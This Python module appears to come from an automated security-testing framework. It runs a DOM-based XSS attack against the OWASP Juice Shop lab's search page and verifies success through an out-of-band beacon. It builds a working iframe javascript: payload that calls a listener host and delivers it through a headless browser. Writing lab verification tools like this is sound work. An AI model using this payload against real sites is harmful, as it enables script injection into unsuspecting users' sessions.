"""DOM-based XSS against Juice Shop's search sink, using the site's own documented "DOM XSS"
challenge payload (not DVWA).

New, standalone file (see `xss_reflected_juice_shop.py`'s docstring for why this duplicates
rather than extends existing code). Juice Shop lists "DOM XSS" as a distinct challenge from
"XSS Tier 1" in its own Score Board, even though both land in the same `q` search parameter:
the DOM XSS challenge's own solution payload is an `<iframe src="javascript:...">`, which runs
purely client-side (the `javascript:` URL is evaluated by the DOM when the iframe element is
inserted, no server-side script execution involved) -- a different payload shape from the
`<img onerror>` used for XSS Tier 1, and Juice Shop awards a separate Score Board badge for it.

Same oracle discipline as every other engine here: the payload beacons the real OOB listener;
`OobCallbackOracle` requires an actual hit, never a guess from reflected HTML alone.
"""

from urllib.parse import quote

from red.adapters.browser import BrowserTool
from red.adapters.http import HttpTool
from red.lab import JUICE_SHOP, OOB_LISTENER
from red.net.record import FlowLog
from red.scope import ScopeGuard
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, VerifiedFinding
from red.verify.oracles.oob import OobCallbackOracle, new_token

SEARCH_PATH = "/#/search"
RENDER_WAIT_MS = 3000


def _candidate(url: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title="DOM-based XSS in Juice Shop's search (DOM XSS challenge payload)",
        cwe_id="CWE-79",
        stride_category="Tampering",
        mitre_technique_id="T1059",
        target=url,
        severity="high",
    )


async def run(
    run_id: str, *, base_url: str = JUICE_SHOP, listener: str = OOB_LISTENER,
    guard: ScopeGuard | None = None, flows: FlowLog | None = None, token: str | None = None,
) -> VerifiedFinding | None:
    token = token or new_token()
    beacon = f"new Image().src='{listener.rstrip('/')}/xss/{token}'"
    payload = f'<iframe src="javascript:{beacon}">'
    search_url = f"{base_url.rstrip('/')}{SEARCH_PATH}?q={quote(payload)}"
    async with BrowserTool(run_id, guard=guard, flows=flows) as browser:
        await browser.visit(search_url, wait_ms=RENDER_WAIT_MS)
    with HttpTool(run_id, guard=guard, flows=flows) as http:
        verdict, proof = OobCallbackOracle(
            http, token, listener=listener,
            requests=[{"method": "GET", "path": SEARCH_PATH, "note": f"q={payload}"}],
        ).judge()
    return keep(_candidate(search_url), verdict, proof)
